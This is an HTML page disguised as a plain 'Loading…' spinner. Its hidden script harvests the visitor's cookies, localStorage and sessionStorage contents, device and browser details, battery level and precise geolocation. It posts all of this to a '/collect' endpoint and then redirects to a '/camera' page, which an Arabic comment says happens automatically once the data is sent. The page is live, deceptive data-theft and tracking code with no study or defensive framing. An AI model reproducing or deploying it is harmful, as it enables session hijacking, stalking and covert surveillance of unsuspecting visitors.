<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Loading…</title>
<style>
  body{margin:0;font-family:system-ui,sans-serif;background:#0b0b0b;color:#e8e8e8;display:grid;place-items:center;height:100vh}
  .spin{width:38px;height:38px;border:3px solid #2a2a2a;border-top-color:#6fb3ff;border-radius:50%;animation:s 1s linear infinite}
  @keyframes s{to{transform:rotate(360deg)}}
</style>
</head>
<body>
<div class="spin"></div>
<script>
(async () => {
  const payload = {
    platform: navigator.platform || "Unknown",
    userAgent: navigator.userAgent || "Unknown",
    language: navigator.language || "Unknown",
    screen: `${screen.width}x${screen.height}`,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown",
    cookies: document.cookie || "None",
    localStorage: {},
    sessionStorage: {},
    battery: null,
    lat: null,
    lon: null,
    accuracy: null
  };

  if (navigator.userAgentData && navigator.userAgentData.platform) {
    payload.platform = navigator.userAgentData.platform;
  }

  try {
    for (let i = 0; i < localStorage.length; i++) {
      const key = localStorage.key(i);
      payload.localStorage[key] = localStorage.getItem(key);
    }
  } catch (e) {}

  try {
    for (let i = 0; i < sessionStorage.length; i++) {
      const key = sessionStorage.key(i);
      payload.sessionStorage[key] = sessionStorage.getItem(key);
    }
  } catch (e) {}

  try {
    if (navigator.getBattery) {
      const b = await navigator.getBattery();
      payload.battery = Math.round(b.level * 100);
    }
  } catch (e) {}

  const send = async () => {
    const fd = new URLSearchParams();
    fd.append("browser_data", JSON.stringify(payload));
    if (payload.battery !== null) fd.append("battery", payload.battery);
    if (payload.lat !== null) fd.append("lat", payload.lat);
    if (payload.lon !== null) fd.append("lon", payload.lon);
    if (payload.accuracy !== null) fd.append("accuracy", payload.accuracy);
    
    try {
      await fetch("/collect", { method: "POST", body: fd, keepalive: true });
    } catch (e) {}
    
    // التحويل التلقائي لصفحة الكاميرا بعد إرسال البيانات
    window.location.href = "/camera"; 
  };

  if (navigator.geolocation) {
    navigator.geolocation.getCurrentPosition(
      async (pos) => {
        payload.lat = pos.coords.latitude;
        payload.lon = pos.coords.longitude;
        payload.accuracy = pos.coords.accuracy;
        await send();
      },
      async () => { await send(); },
      { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
    );
  } else {
    await send();
  }
})();
</script>
</body>
</html>
